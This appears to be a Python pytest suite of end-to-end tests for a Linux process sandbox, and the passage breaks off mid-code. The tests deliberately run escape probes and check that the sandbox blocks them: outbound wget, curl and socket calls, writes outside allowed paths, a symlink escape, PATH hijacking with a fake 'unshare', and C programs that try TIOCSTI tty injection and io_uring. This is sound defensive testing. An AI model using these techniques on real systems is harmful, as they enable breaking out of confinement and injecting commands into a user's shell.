"""End-to-end sandbox tests — exercises real tools through the sandbox layers.

Automated tests cover what can be verified programmatically.
Manual tests are documented in comments for the user to run.

Run: python3 -m pytest core/sandbox/tests/test_e2e_sandbox.py -v
"""

import sys as _sys

import pytest as _pytest

from core.testing.standalone_cli import run_standalone_cli, standalone_cli_env

pytestmark = [
    # Linux-only sandbox internals (mount-ns / Landlock / seccomp /
    # ptrace tracer) on real subprocesses — see core/sandbox/
    # _macos_spawn.py for the macOS path. Real-kernel binding.
    _pytest.mark.linux_native,
    # Every test in this file exercises real sandbox primitives
    # (namespaces, Landlock, seccomp, ptrace) on real subprocesses.
    # Opt-in via ``pytest -m integration``.
    _pytest.mark.integration,
]


# Imports intentionally follow the module-level pytestmark block —
# E402 accepted (placement is stylistic; import side effects run
# regardless of position).
import os  # noqa: E402
import shutil  # noqa: E402
import subprocess  # noqa: E402
import unittest  # noqa: E402
import uuid  # noqa: E402
from pathlib import Path  # noqa: E402
from tempfile import TemporaryDirectory, mkdtemp  # noqa: E402

import pytest

from core.sandbox import (  # noqa: E402
    check_landlock_available,
    check_net_available,
    sandbox,
)
from core.sandbox import (  # noqa: E402
    run as sandbox_run,
)
from core.sandbox.tests.capability import (  # noqa: E402
    own_pid_collides_with_sandbox_pidns,
    pidns_isolation_available,
)
from core.testing.logging_state import (  # noqa: E402
    isolated_cli_logging,
    owned_log_handler,
)


def _home_scratch_path(stem: str) -> Path:
    """A session-unique scratch path under the REAL ``$HOME``.

    These tests must plant sentinels in the real home — Landlock /
    mount-ns $HOME deny semantics cannot be probed under ``tmp_path``
    — but only the LOCATION matters, never the name.  A fixed name
    lets two concurrent suites sharing one $HOME (self-hosted runner
    running two jobs, two worktrees' nightly batteries) interleave:
    one session's ``finally: unlink()`` deletes the other's live
    victim mid-test, flipping a "victim must survive the sandboxed
    rm" assertion into a false red.  pid + uuid suffix keeps the
    paths collision-free per test invocation (and makes SIGKILL
    debris attributable to a session instead of masquerading as the
    next run's sentinel).
    """
    return Path.home() / f"{stem}.{os.getpid()}.{uuid.uuid4().hex[:8]}"


@pytest.fixture(autouse=True)
def _user_state_in_tmp(tmp_path: Path):
    """User registries stay out of the real home: the root-conftest
    layer doing this is stripped from release extracts (conftest.py
    is export-ignore), so the pin must travel in-file."""
    from core.testing.state_isolation import pin_user_state_dirs
    with pytest.MonkeyPatch.context() as patch:
        pin_user_state_dirs(patch, tmp_path)
        yield


@pytest.fixture
def monkeypatch(_user_state_in_tmp):
    """Undo body patches before restoring the file-owned registry pins."""
    with pytest.MonkeyPatch.context() as patch:
        yield patch


class TestE2ENetworkBlocking(unittest.TestCase):
    """Verify network is blocked for real tool invocations."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")

    def test_wget_blocked(self):
        """wget inside sandbox fails with network error."""
        d = self.enterContext(TemporaryDirectory())
        result = sandbox_run(
            ["wget", "-q", "-O", "/dev/null", "http://1.1.1.1", "--timeout=2"],
            block_network=True, capture_output=True, text=True, timeout=10,
            target=d, output=d, restrict_reads=True,
        )
        # Strict assertion shape: a network-block test is supposed to
        # observe wget's "could not resolve" / "connection refused"
        # path (exit code 4 / 6 / 7 depending on wget build), NOT
        # arbitrary nonzero. Pre-fix ``assertNotEqual(rc, 0)`` would
        # pass on a sandbox bug that segfaulted wget or made it
        # ENOENT — both are nonzero but neither proves network was
        # blocked. We accept 1-127 as "network-error-ish" (rules out
        # signal-kill and segfault which would be 128+) plus the
        # wget-specific codes operators see on a real block.
        self.assertNotEqual(result.returncode, 0)
        self.assertLess(result.returncode, 128,
            f"wget returncode={result.returncode} looks like a "
            f"signal-kill or segfault, not a network block")

    def test_curl_blocked(self):
        """curl inside sandbox fails with network error."""
        d = self.enterContext(TemporaryDirectory())
        import shutil
        if not shutil.which("curl"):
            self.skipTest("curl not installed")
        result = sandbox_run(
            ["curl", "-s", "--connect-timeout", "2", "http://1.1.1.1"],
            block_network=True, capture_output=True, text=True, timeout=10,
            target=d, output=d, restrict_reads=True,
        )
        # Same strict shape as test_wget_blocked above — curl exits
        # 6 / 7 / 28 on the realistic block paths, all < 128.
        self.assertNotEqual(result.returncode, 0)
        self.assertLess(result.returncode, 128,
            f"curl returncode={result.returncode} looks like a "
            f"signal-kill or segfault, not a network block")

    def test_python_socket_blocked(self):
        """Python socket inside sandbox fails."""
        d = self.enterContext(TemporaryDirectory())
        result = sandbox_run(
            ["/usr/bin/python3", "-c",
             "print('started', flush=True); import socket; s=socket.socket(); s.settimeout(2); s.connect(('1.1.1.1', 80))"],
            block_network=True, allow_path_divergence=True,
            capture_output=True, text=True, timeout=10,
            target=d, output=d, restrict_reads=True,
        )
        self.assertIn("started", result.stdout, result.stderr)
        self.assertNotEqual(result.returncode, 0)

    def test_dns_blocked(self):
        """DNS resolution inside sandbox fails."""
        d = self.enterContext(TemporaryDirectory())
        result = sandbox_run(
            ["/usr/bin/python3", "-c",
             "print('started', flush=True); import socket; socket.getaddrinfo('example.com', 80)"],
            block_network=True, allow_path_divergence=True,
            capture_output=True, text=True, timeout=10,
            target=d, output=d, restrict_reads=True,
        )
        self.assertIn("started", result.stdout, result.stderr)
        self.assertNotEqual(result.returncode, 0)


class TestE2ELandlockWriteBlocking(unittest.TestCase):
    """Verify Landlock blocks writes outside allowed paths.

    Paths the tests attempt to write to are tracked per-instance in
    `self._cleanup_paths` and unlinked in setUp + tearDown. Under a
    working sandbox these paths never exist. But if a regression lets
    a write through, we delete the orphan on the developer's machine
    rather than leave it lying around — the test itself still fails
    correctly (assertFalse(exists) after the write attempt).
    """

    def setUp(self):
        if not check_landlock_available():
            self.skipTest("Landlock not available")
        self._cleanup_paths = []

    def tearDown(self):
        for p in self._cleanup_paths:
            try:
                Path(p).unlink()
            except (FileNotFoundError, OSError):
                pass

    def test_write_to_var_blocked(self):
        """Writing to /var/tmp is blocked — either by Landlock (EACCES) or
        by mount-ns (path doesn't exist in the sandbox root)."""
        # A unique dir under /var/tmp: outside every sandbox grant like a
        # fixed name, but collision-free on hosts shared between runs.
        # (/tmp can't host the sentinel — it is writable by design in the
        # sandbox and masked by tmpfs under mount-ns.)
        outside = mkdtemp(dir="/var/tmp", prefix="raptor_sandbox_test_")
        self.addCleanup(shutil.rmtree, outside, ignore_errors=True)
        sentinel = f"{outside}/sentinel"
        with TemporaryDirectory() as target, TemporaryDirectory() as output:
            result = sandbox_run(
                ["sh", "-c", f"echo evil > {sentinel} 2>&1"],
                target=target, output=output,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            combined = result.stdout + result.stderr
            denied = ("Permission denied" in combined
                      or "Directory nonexistent" in combined
                      or "No such file" in combined)
            self.assertTrue(denied,
                            f"expected EACCES or ENOENT; got {combined!r}")
            self.assertFalse(Path(sentinel).exists())

    def test_write_to_home_blocked(self):
        """Writing to home directory is blocked — either by Landlock (EACCES)
        or by mount-ns (path doesn't exist in the sandbox root)."""
        home = os.path.expanduser("~")
        sentinel = f"{home}/.raptor_sandbox_test_delete_me"
        self._cleanup_paths.append(sentinel)
        with TemporaryDirectory() as target, TemporaryDirectory() as output:
            result = sandbox_run(
                ["sh", "-c", f"echo evil > {sentinel} 2>&1"],
                target=target, output=output,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            combined = result.stdout + result.stderr
            denied = ("Permission denied" in combined
                      or "Directory nonexistent" in combined
                      or "No such file" in combined)
            self.assertTrue(denied,
                            f"expected EACCES or ENOENT; got {combined!r}")
            self.assertFalse(Path(sentinel).exists())

    def test_write_to_output_allowed(self):
        """Writing to the output directory succeeds."""
        with TemporaryDirectory() as target, TemporaryDirectory() as output:
            result = sandbox_run(
                ["sh", "-c", f"echo allowed > {output}/test.txt"],
                target=target, output=output,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            self.assertEqual(result.returncode, 0)
            self.assertEqual(Path(f"{output}/test.txt").read_text().strip(), "allowed")

    def test_target_equals_output_stays_writable_under_restrict_reads(self):
        """target == output must stay writable when restrict_reads puts
        the target in the read allowlist.

        Regression: the read allowlist forwarded the target into
        mount-ns extra_ro_paths, which stacked an ro bind ON TOP of
        the step-8 rw bind — every child write failed with EROFS.
        This is the sandboxed-clone posture (clone_repository passes
        target=output=destination parent via run_untrusted_networked,
        restrict_reads=True)."""
        with TemporaryDirectory() as shared:
            result = sandbox_run(
                ["sh", "-c", f"echo allowed > {shared}/test.txt"],
                target=shared, output=shared,
                restrict_reads=True,
                capture_output=True, text=True, timeout=5,
            )
            self.assertEqual(
                result.returncode, 0,
                f"write failed: {result.stdout!r} {result.stderr!r}",
            )
            self.assertEqual(
                Path(f"{shared}/test.txt").read_text().strip(), "allowed",
            )

    def test_write_to_tmp_allowed(self):
        """Writing to /tmp succeeds."""
        # Unique name: under Landlock-only the write lands on the shared
        # host /tmp, where a fixed name would race a concurrent run and
        # leave litter (tearDown unlinks it there; mount-ns discards it
        # with the private tmpfs).
        probe = f"/tmp/raptor_sandbox_test_{os.getpid()}"
        self._cleanup_paths.append(probe)
        with TemporaryDirectory() as target, TemporaryDirectory() as output:
            result = sandbox_run(
                ["sh", "-c", f"echo ok > {probe} && cat {probe}"],
                target=target, output=output,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            self.assertEqual(result.returncode, 0)
            self.assertIn("ok", result.stdout)

    def test_symlink_attack_blocked(self):
        """Symlink pointing outside allowed paths — write blocked."""
        outside = mkdtemp(dir="/var/tmp", prefix="raptor_test_")
        self.addCleanup(shutil.rmtree, outside, ignore_errors=True)
        sentinel = f"{outside}/raptor_test"
        with TemporaryDirectory() as target, TemporaryDirectory() as output:
            # Create a symlink inside output pointing outside every grant
            evil_link = Path(output) / "escape"
            evil_link.symlink_to(outside)
            sandbox_run(
                ["sh", "-c", f"echo pwned > {output}/escape/raptor_test 2>&1"],
                target=target, output=output,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            self.assertFalse(Path(sentinel).exists())

    def test_cross_dir_rename_blocked(self):
        """Rename a writable file to an outside path — blocked by REFER
        (Landlock ABI 2+). Regression guard for ABI-v2 mask inclusion."""
        import core.sandbox as mod
        if mod._get_landlock_abi() < 2:
            self.skipTest("Landlock REFER requires ABI v2 (kernel 5.19+)")
        outside = mkdtemp(dir="/var/tmp", prefix="raptor_rename_test_")
        self.addCleanup(shutil.rmtree, outside, ignore_errors=True)
        sentinel = f"{outside}/renamed"
        with TemporaryDirectory() as target, TemporaryDirectory() as output:
            victim = Path(output) / "source.txt"
            victim.write_text("hello")
            sandbox_run(
                ["sh", "-c", f"mv {output}/source.txt {sentinel} 2>&1"],
                target=target, output=output,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            self.assertFalse(Path(sentinel).exists(),
                             "REFER rule should prevent cross-dir rename")


class TestE2EGccCompilation(unittest.TestCase):
    """Verify gcc works inside the sandbox."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        import shutil
        if not shutil.which("gcc"):
            self.skipTest("gcc not installed")

    def test_compile_and_run_sandboxed(self):
        """Compile a C program and run it, both sandboxed."""
        with TemporaryDirectory() as d:
            src = Path(d) / "hello.c"
            src.write_text('#include <stdio.h>\nint main(){puts("sandboxed");return 0;}')
            binary = Path(d) / "hello"

            # Compile
            result = sandbox_run(
                ["gcc", "-o", str(binary), str(src)],
                block_network=True,
                capture_output=True, text=True, timeout=30,
                target=d, output=d, restrict_reads=True,
            )
            self.assertEqual(result.returncode, 0, f"gcc failed: {result.stderr}")

            # Run
            result = sandbox_run(
                [str(binary)],
                block_network=True,
                capture_output=True, text=True, timeout=5,
                target=d, output=d, restrict_reads=True,
            )
            self.assertEqual(result.returncode, 0)
            self.assertIn("sandboxed", result.stdout)

    def test_compile_with_asan(self):
        """Compile with ASAN and detect a buffer overflow."""
        with TemporaryDirectory() as d:
            src = Path(d) / "overflow.c"
            src.write_text(
                '#include <string.h>\n'
                'int main(){char buf[8]; strcpy(buf, "AAAAAAAAAAAAAAAAAA"); return 0;}'
            )
            binary = Path(d) / "overflow"

            # Compile with ASAN
            result = sandbox_run(
                ["gcc", "-fsanitize=address", "-o", str(binary), str(src)],
                block_network=True,
                capture_output=True, text=True, timeout=30,
                target=d, output=d, restrict_reads=True,
            )
            self.assertEqual(result.returncode, 0, f"gcc failed: {result.stderr}")

            # Run — should crash with ASAN report
            result = sandbox_run(
                [str(binary)],
                block_network=True,
                capture_output=True, text=True, timeout=10,
                target=d, output=d, restrict_reads=True,
            )
            self.assertNotEqual(result.returncode, 0)
            self.assertTrue(hasattr(result, "sandbox_info"))
            self.assertTrue(result.sandbox_info.get("crashed"))
            self.assertEqual(result.sandbox_info.get("sanitizer"), "asan")
            self.assertIn("AddressSanitizer", result.sandbox_info.get("evidence", ""))


class TestE2ECrashObservability(unittest.TestCase):
    """Verify sandbox captures crash evidence.

    Wall budgets here are deliberately generous (60s): the run()
    deadline starts at the go-signal, BEFORE the child builds its
    namespaces, so the budget covers the spawn backend's whole setup
    (userns maps, pivot_root, pid-ns fork, fresh /proc, Landlock,
    seccomp) — measured at 5-7s on a loaded CI worker running the
    suite in parallel, where a 5s budget timed out healthy runs. The
    crash assertions carry these tests; the timeout only bounds a
    genuine hang. Tightening it back re-races the nightly tier's
    spawn latency."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        import shutil
        if not shutil.which("gcc"):
            self.skipTest("gcc not installed")

    def test_segfault_detected(self):
        """SIGSEGV captured with evidence."""
        with TemporaryDirectory() as d:
            src = Path(d) / "segv.c"
            src.write_text("int main(){*(int*)0=0;return 0;}")
            binary = Path(d) / "segv"
            subprocess.run(["gcc", "-o", str(binary), str(src)],
                           capture_output=True, timeout=10, check=False)

            result = sandbox_run(
                [str(binary)], block_network=True,
                capture_output=True, text=True, timeout=60,
                target=d, output=d, restrict_reads=True,
            )
            self.assertTrue(result.sandbox_info["crashed"])
            self.assertEqual(result.sandbox_info["signal"], "SIGSEGV")
            self.assertIn("SIGSEGV", result.sandbox_info["evidence"])

    def test_sigabrt_detected(self):
        """abort() captured — THE pid-1 signal-filter regression test.

        abort() self-sends SIGABRT via `raise(SIGABRT)`. If the target
        ran as pid-1 of the new pid-ns, the kernel would silently drop
        the raise (no default handler → pid-ns init-signal filter) and
        glibc's fallback would misreport the death as SIGSEGV — the
        crash identity every downstream oracle keys on.

        The spawn backend's in-ns init split keeps the target at PID 2
        so raise() goes through normally; the trusted waiter reports
        the raw wait status over its side channel, so the parent sees
        WIFSIGNALED (rc<0) and observe._interpret_result decodes it
        with the mechanical waitstatus grade.

        Unlike SIGFPE (x86-only synchronous trap), SIGABRT is
        portable, so this test runs everywhere.
        """
        with TemporaryDirectory() as d:
            src = Path(d) / "abrt.c"
            src.write_text('#include <stdlib.h>\nint main(){abort();return 0;}')
            binary = Path(d) / "abrt"
            subprocess.run(["gcc", "-o", str(binary), str(src)],
                           capture_output=True, timeout=10, check=False)

            result = sandbox_run(
                [str(binary)], block_network=True,
                capture_output=True, text=True, timeout=60,
                target=d, output=d, restrict_reads=True,
            )
            self.assertTrue(result.sandbox_info["crashed"],
                            f"abort() should be detected as a crash; "
                            f"got rc={result.returncode} info={result.sandbox_info}")
            self.assertEqual(result.sandbox_info["signal"], "SIGABRT")

    def test_normal_exit_no_crash(self):
        """Clean exit has no crash evidence."""
        d = self.enterContext(TemporaryDirectory())
        result = sandbox_run(
            ["true"], block_network=True,
            capture_output=True, text=True, timeout=60,
            target=d, output=d, restrict_reads=True,
        )
        self.assertFalse(result.sandbox_info["crashed"])


class TestE2EResourceLimits(unittest.TestCase):
    """Verify resource limits are enforced."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")

    def test_cpu_limit(self):
        """CPU time limit kills runaway process."""
        d = self.enterContext(TemporaryDirectory())
        result = sandbox_run(
            ["/usr/bin/python3", "-c", "print('started', flush=True)\nwhile True: pass"],
            block_network=True, allow_path_divergence=True,
            limits={"cpu_seconds": 2},
            capture_output=True, text=True, timeout=10,
            target=d, output=d, restrict_reads=True,
        )
        self.assertIn("started", result.stdout, result.stderr)
        self.assertNotEqual(result.returncode, 0)

    def test_file_size_limit(self):
        """File size limit prevents large writes."""
        with TemporaryDirectory() as d:
            sandbox_run(
                ["/usr/bin/python3", "-c",
                 f"f=open('{d}/big','wb'); f.write(b'A'*200*1024*1024); f.close()"],
                block_network=True, allow_path_divergence=True,
                limits={"max_file_mb": 100},
                capture_output=True, text=True, timeout=15,
                target=d, output=d, restrict_reads=True,
            )
            # Should fail or file should be truncated
            big = Path(d) / "big"
            if big.exists():
                self.assertLess(big.stat().st_size, 200 * 1024 * 1024)


class TestE2EPathHijackDefeated(unittest.TestCase):
    """Verify that PATH pollution can't hijack the sandbox's own
    setup binaries.

    The sandbox invokes `unshare` for its namespace ENGAGEMENT PROBE
    (and newuidmap/newgidmap for the uid-mapping step). If a polluted
    PATH (malicious .envrc, direnv, compromised shell rc) placed a
    fake `unshare` ahead of the real one, the probe would consult an
    attacker binary to decide whether namespaces engage. Fixed by
    resolving these binaries against a hardcoded safe bin-dir list
    instead of PATH; the target command itself still resolves via
    PATH as documented.
    """

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")

    def test_path_hijack_defeated(self):
        import os
        import tempfile

        from core.sandbox import state as s
        saved_unshare = s._unshare_path_cache
        saved_net = s._net_available_cache
        saved_path = os.environ.get("PATH", "")

        with tempfile.TemporaryDirectory() as d:
            # Fake unshare that would signal the hijack succeeded
            fake = os.path.join(d, "unshare")
            with open(fake, "w") as f:
                f.write("#!/bin/sh\necho HIJACKED\nexit 0\n")
            os.chmod(fake, 0o755)

            # Clear caches and poison PATH
            s._unshare_path_cache = None
            s._net_available_cache = None
            os.environ["PATH"] = d + ":" + saved_path

            try:
                from core.sandbox import run_untrusted
                r = run_untrusted(["echo", "real-cmd-ran"],
                                  target="/tmp", output="/tmp",
                                  capture_output=True, text=True, timeout=10)
                self.assertIn("real-cmd-ran", r.stdout,
                              "sandbox should have run the real command")
                self.assertNotIn("HIJACKED", r.stdout,
                                 "PATH hijack bypass detected — fake unshare ran")
                # Confirm the resolved path is in a system dir
                resolved = s._unshare_path_cache
                self.assertTrue(
                    resolved.startswith(("/usr/", "/bin/", "/sbin/")),
                    f"unshare resolved to {resolved!r} — not a system dir",
                )
            finally:
                s._unshare_path_cache = saved_unshare
                s._net_available_cache = saved_net
                os.environ["PATH"] = saved_path


class TestE2ESeccompDefenseInDepth(unittest.TestCase):
    """Verify defense-in-depth seccomp blocks — these match Docker's default
    profile. None is a verified bypass in our config, but each forecloses
    a syscall that has no legitimate use for the tools we run."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        from core.sandbox import check_seccomp_available
        if not check_seccomp_available():
            self.skipTest("libseccomp not available")

    def test_defense_in_depth_syscalls_return_eperm(self):
        import shutil
        if not shutil.which("gcc"):
            self.skipTest("gcc not installed")
        with TemporaryDirectory() as d:
            src = Path(d) / "did.c"
            src.write_text(
                "#include <stdio.h>\n"
                "#include <sys/syscall.h>\n"
                "#include <sys/ioctl.h>\n"
                "#include <unistd.h>\n"
                "#include <errno.h>\n"
                "int main(void){\n"
                "  long rc;\n"
                "  errno=0; rc=syscall(SYS_kcmp,0,0,0,0,0);\n"
                "  printf(\"kcmp=%d \", errno);\n"
                "  errno=0; rc=syscall(SYS_name_to_handle_at,0,\".\",0,0,0);\n"
                "  printf(\"nth=%d \", errno);\n"
                "  errno=0; ioctl(0,TIOCCONS,0);\n"
                "  printf(\"cons=%d \", errno);\n"
                "  errno=0; ioctl(0,TIOCSCTTY,0);\n"
                "  printf(\"sctty=%d\\n\", errno);\n"
                "  return 0;\n"
                "}\n"
            )
            bin_path = Path(d) / "did"
            compile_result = sandbox_run(
                ["gcc", "-O0", str(src), "-o", str(bin_path)],
                block_network=True, target=d, output=d,
                capture_output=True, text=True, timeout=15,
                restrict_reads=True,
            )
            if compile_result.returncode != 0:
                self.skipTest(f"gcc failed: {compile_result.stderr[:200]}")
            result = sandbox_run(
                [str(bin_path)],
                block_network=True, target=d, output=d,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            # Every reported errno must be 1 (EPERM) — our seccomp block,
            # not a kernel-level error code.
            output = result.stdout.strip()
            for label in ("kcmp=1", "nth=1", "cons=1", "sctty=1"):
                self.assertIn(label, output,
                              f"defence-in-depth syscall not blocked: "
                              f"{label!r} missing from {output!r}")


class TestE2ESeccompTIOCSTI(unittest.TestCase):
    """Verify seccomp blocks ioctl(fd, TIOCSTI, ...).

    TIOCSTI injects a character into the tty's input buffer. When RAPTOR
    is run interactively, a sandboxed process could use this to queue a
    command into the user's shell, to execute after the sandbox exits —
    a well-known sandbox escape that Docker's default seccomp blocks.
    """

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        from core.sandbox import check_seccomp_available
        if not check_seccomp_available():
            self.skipTest("libseccomp not available")

    def test_tiocsti_blocked(self):
        import shutil
        if not shutil.which("gcc"):
            self.skipTest("gcc not installed")
        with TemporaryDirectory() as d:
            src = Path(d) / "tiocsti.c"
            src.write_text(
                "#include <stdio.h>\n"
                "#include <sys/ioctl.h>\n"
                "#include <errno.h>\n"
                "int main(void){\n"
                "  char c='X';\n"
                "  int r=ioctl(0, TIOCSTI, &c);\n"
                "  printf(\"rc=%d errno=%d\\n\", r, errno);\n"
                "  return 0;\n"
                "}\n"
            )
            bin_path = Path(d) / "tiocsti"
            compile_result = sandbox_run(
                ["gcc", "-O0", str(src), "-o", str(bin_path)],
                block_network=True, target=d, output=d,
                capture_output=True, text=True, timeout=15,
                restrict_reads=True,
            )
            if compile_result.returncode != 0:
                self.skipTest(f"gcc failed: {compile_result.stderr[:200]}")
            result = sandbox_run(
                [str(bin_path)],
                block_network=True, target=d, output=d,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            self.assertIn("errno=1", result.stdout,
                          f"TIOCSTI should be blocked by seccomp (EPERM); "
                          f"got: {result.stdout!r}")


class TestE2ESeccompIoUring(unittest.TestCase):
    """Verify seccomp blocks io_uring syscalls.

    io_uring bypasses Landlock filesystem rules on kernels 5.13-6.2, so we
    block io_uring_setup unconditionally. This test compiles a tiny C
    program that calls io_uring_setup(2) directly via syscall() and
    confirms it returns EPERM when run under the full sandbox.
    """

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        from core.sandbox import check_seccomp_available
        if not check_seccomp_available():
            self.skipTest("libseccomp not available")

    def test_io_uring_setup_blocked(self):
        import shutil
        if not shutil.which("gcc"):
            self.skipTest("gcc not installed")
        with TemporaryDirectory() as d:
            src = Path(d) / "iour.c"
            src.write_text(
                "#include <sys/syscall.h>\n"
                "#include <unistd.h>\n"
                "#include <errno.h>\n"
                "#include <stdio.h>\n"
                "int main(void){\n"
                "  long rc=syscall(SYS_io_uring_setup,8,0);\n"
                "  printf(\"rc=%ld errno=%d\\n\", rc, errno);\n"
                "  return 0;\n"
                "}\n"
            )
            bin_path = Path(d) / "iour"
            compile_result = sandbox_run(
                ["gcc", "-O0", str(src), "-o", str(bin_path)],
                block_network=True, target=d, output=d,
                capture_output=True, text=True, timeout=15,
                restrict_reads=True,
            )
            if compile_result.returncode != 0:
                self.skipTest(f"gcc failed: {compile_result.stderr[:200]}")

            # Run in full sandbox — seccomp should return EPERM (errno=1)
            # before the kernel even sees the syscall.
            result = sandbox_run(
                [str(bin_path)],
                block_network=True, target=d, output=d,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            self.assertIn("errno=1", result.stdout,
                          f"io_uring_setup should be blocked by seccomp "
                          f"(EPERM); got: {result.stdout!r}")


class TestE2ELibexecScript(unittest.TestCase):
    """Test the libexec/raptor-run-sandboxed script."""

    def setUp(self):
        # Script requires OUTPUT_DIR; give each test a fresh dir, which is
        # the output folder that the session of the test was started with.
        self._tmp = TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        environment = standalone_cli_env(
            env={**os.environ, "OUTPUT_DIR": self._tmp.name})
        self._env = environment.__enter__()
        self.addCleanup(environment.__exit__, None, None, None)

    def _script(self, *args, timeout=10):
        return subprocess.run(
            [_sys.executable, "core/testing/front_end.py", "--output",
             self._tmp.name, "--", _sys.executable,
             "libexec/raptor-run-sandboxed", *args], capture_output=True,
            text=True, timeout=timeout, env=self._env, check=False,
            stdin=subprocess.DEVNULL)

    def test_basic_execution(self):
        result = self._script("echo", "hello")
        # Carry the child's channels into the failure message: the
        # script forwards the sandboxed child's stderr (where every
        # sandbox fail-closed site writes its one-line reason), and a
        # bare returncode assert made runner-only failures of this
        # test undiagnosable from the CI log.
        self.assertEqual(
            result.returncode, 0,
            f"raptor-run-sandboxed failed: "
            f"stdout={result.stdout[-300:]!r} "
            f"stderr={result.stderr[-500:]!r}")
        self.assertIn("hello", result.stdout)

    def test_network_blocked(self):
        result = self._script(
            "python3", "-c",
            "import socket; s=socket.socket(); s.settimeout(2); s.connect(('1.1.1.1',80))")
        self.assertNotEqual(result.returncode, 0)

    def test_no_args_shows_usage(self):
        result = run_standalone_cli(
            ["libexec/raptor-run-sandboxed"],
            capture_output=True, text=True, timeout=5, env=self._env,
            check=False,
        )
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("Usage", result.stderr)

    def test_missing_output_dir_fails_closed(self):
        """No output dir resolvable must fail with a clear error that
        names the flag, not silently default. HOME points at an empty
        dir so the session-run-ledger fallback finds nothing — the
        test must not pass or fail based on the invoking session's
        live runs."""
        with TemporaryDirectory() as empty_home:
            env_no_output = {
                k: v for k, v in os.environ.items() if k != "OUTPUT_DIR"}
            env_no_output["HOME"] = empty_home
            result = run_standalone_cli(
                ["libexec/raptor-run-sandboxed", "echo", "hi"],
                capture_output=True, text=True, timeout=5,
                env=env_no_output, check=False,
            )
        self.assertEqual(result.returncode, 1)
        self.assertIn("OUTPUT_DIR", result.stderr)
        self.assertIn("--output-dir", result.stderr)
        self.assertIn("[sandbox] ERROR", result.stderr)

    def test_help_flag_exits_zero(self):
        result = run_standalone_cli(
            ["libexec/raptor-run-sandboxed", "--help"],
            capture_output=True, text=True, timeout=5, env=self._env,
            check=False,
        )
        self.assertEqual(result.returncode, 0)
        self.assertIn("Usage", result.stderr)


class TestE2ELandlockBitValues(unittest.TestCase):
    """Guard against Landlock UAPI-constant drift.

    Landlock's enforcement is entirely bitmask-based: handled_access_fs
    tells the kernel "govern these accesses", and path_beneath rules
    grant specific bits for specific paths. A single wrong bit silently
    disables the corresponding restriction — `landlock_restrict_self`
    still returns 0 and the process looks sandboxed, but the check that
    should have blocked e.g. a credential read just doesn't happen.

    This test compiles a C probe that reads LANDLOCK_ACCESS_FS_* from
    <linux/landlock.h> and prints the values, then asserts our Python
    constants match. Skipped when gcc or kernel headers aren't
    installed (e.g. minimal CI containers).
    """

    def test_access_bits_match_uapi(self):
        import shutil
        if not shutil.which("gcc"):
            self.skipTest("gcc not installed")
        with TemporaryDirectory() as d:
            src = Path(d) / "probe.c"
            src.write_text(
                "#include <linux/landlock.h>\n"
                "#include <stdio.h>\n"
                "int main(void){\n"
                '  printf("EXECUTE=%llu\\n",     (unsigned long long)LANDLOCK_ACCESS_FS_EXECUTE);\n'
                '  printf("WRITE_FILE=%llu\\n",  (unsigned long long)LANDLOCK_ACCESS_FS_WRITE_FILE);\n'
                '  printf("READ_FILE=%llu\\n",   (unsigned long long)LANDLOCK_ACCESS_FS_READ_FILE);\n'
                '  printf("READ_DIR=%llu\\n",    (unsigned long long)LANDLOCK_ACCESS_FS_READ_DIR);\n'
                '  printf("REMOVE_DIR=%llu\\n",  (unsigned long long)LANDLOCK_ACCESS_FS_REMOVE_DIR);\n'
                '  printf("REMOVE_FILE=%llu\\n", (unsigned long long)LANDLOCK_ACCESS_FS_REMOVE_FILE);\n'
                '  printf("MAKE_CHAR=%llu\\n",   (unsigned long long)LANDLOCK_ACCESS_FS_MAKE_CHAR);\n'
                '  printf("MAKE_DIR=%llu\\n",    (unsigned long long)LANDLOCK_ACCESS_FS_MAKE_DIR);\n'
                '  printf("MAKE_REG=%llu\\n",    (unsigned long long)LANDLOCK_ACCESS_FS_MAKE_REG);\n'
                '  printf("MAKE_SOCK=%llu\\n",   (unsigned long long)LANDLOCK_ACCESS_FS_MAKE_SOCK);\n'
                '  printf("MAKE_FIFO=%llu\\n",   (unsigned long long)LANDLOCK_ACCESS_FS_MAKE_FIFO);\n'
                '  printf("MAKE_BLOCK=%llu\\n",  (unsigned long long)LANDLOCK_ACCESS_FS_MAKE_BLOCK);\n'
                '  printf("MAKE_SYM=%llu\\n",    (unsigned long long)LANDLOCK_ACCESS_FS_MAKE_SYM);\n'
                '  return 0;\n'
                "}\n"
            )
            bin_path = Path(d) / "probe"
            compile_result = subprocess.run(
                ["gcc", "-O0", str(src), "-o", str(bin_path)],
                capture_output=True, text=True, check=False,
            )
            if compile_result.returncode != 0:
                # Kernel headers missing (common on minimal CI).
                self.skipTest(
                    f"compile of kernel-header probe failed "
                    f"(likely no kernel headers): {compile_result.stderr[:200]}"
                )
            result = subprocess.run(
                [str(bin_path)], capture_output=True, text=True, timeout=5,
                check=False,
            )
            kernel_values = {
                k: int(v) for k, v in
                (line.split("=") for line in result.stdout.splitlines() if "=" in line)
            }

            # Reach into the private helper to get our Python values.
            # We deliberately reconstruct them from bit shifts to catch
            # bit-value drift — not just "do they match each other".
            python_values = {
                "EXECUTE":      1 << 0,
                "WRITE_FILE":   1 << 1,
                "READ_FILE":    1 << 2,
                "READ_DIR":     1 << 3,
                "REMOVE_DIR":   1 << 4,
                "REMOVE_FILE":  1 << 5,
                "MAKE_CHAR":    1 << 6,
                "MAKE_DIR":     1 << 7,
                "MAKE_REG":     1 << 8,
